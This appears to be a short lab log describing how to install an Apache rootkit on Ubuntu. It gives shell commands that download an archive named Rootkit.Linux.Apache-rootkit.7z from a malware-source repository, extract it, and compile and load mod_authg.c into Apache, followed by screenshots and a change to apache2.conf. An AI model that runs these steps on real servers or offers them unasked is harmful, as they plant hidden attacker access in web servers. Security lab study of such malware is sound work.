# Installing Apache RootKit on Ubuntu: 

On my Xubuntu machine in the terminal emulator I need to run the following commands:

```
sudo apt update

sudo apt install apache2 apache2-dev apache2-utils ncat

cd /tmp

wget -c https://github.com/vxunderground/MalwareSourceCode/blob/main/Linux/Rootkits/Rootkit.Linux.Apache-rootkit.7z

7z e Rootkit.Linux.Apache-rootkit.7z

sudo apxs -c -i mod_authg.c
```

Output from `sudo apt install apache2 apache2-dev apache2-utils ncat`:

![image](https://github.com/user-attachments/assets/a0685259-c830-4ce1-aa31-cd4819b902f5)

Contents of `/tmp` after installation:

![image](https://github.com/user-attachments/assets/28ea7806-aa4a-472b-a3d2-142271c178a8)

Output after running `wget -c https://github.com/vxunderground/MalwareSourceCode/blob/main/Linux/Rootkits/Rootkit.Linux.Apache-rootkit.7z`:

![image](https://github.com/user-attachments/assets/5c463e08-a10f-4e8b-b713-1b27f4391e3a)

Output after 7z e Rootkit.Linux.Apache-rootkit.7z:

![image](https://github.com/user-attachments/assets/5dc72812-e6e3-4a53-9e1f-e2dc44fadf35)

Output after running `sudo apxs -c -i mod_authg.c`:

![image](https://github.com/user-attachments/assets/274bb61a-fc2d-4b82-af10-d44027914b4b)

Added the following to the end of the apache2.conf file:

![image](https://github.com/user-attachments/assets/c4b4a0b9-d474-4d48-9e48-0f82cba1db56)


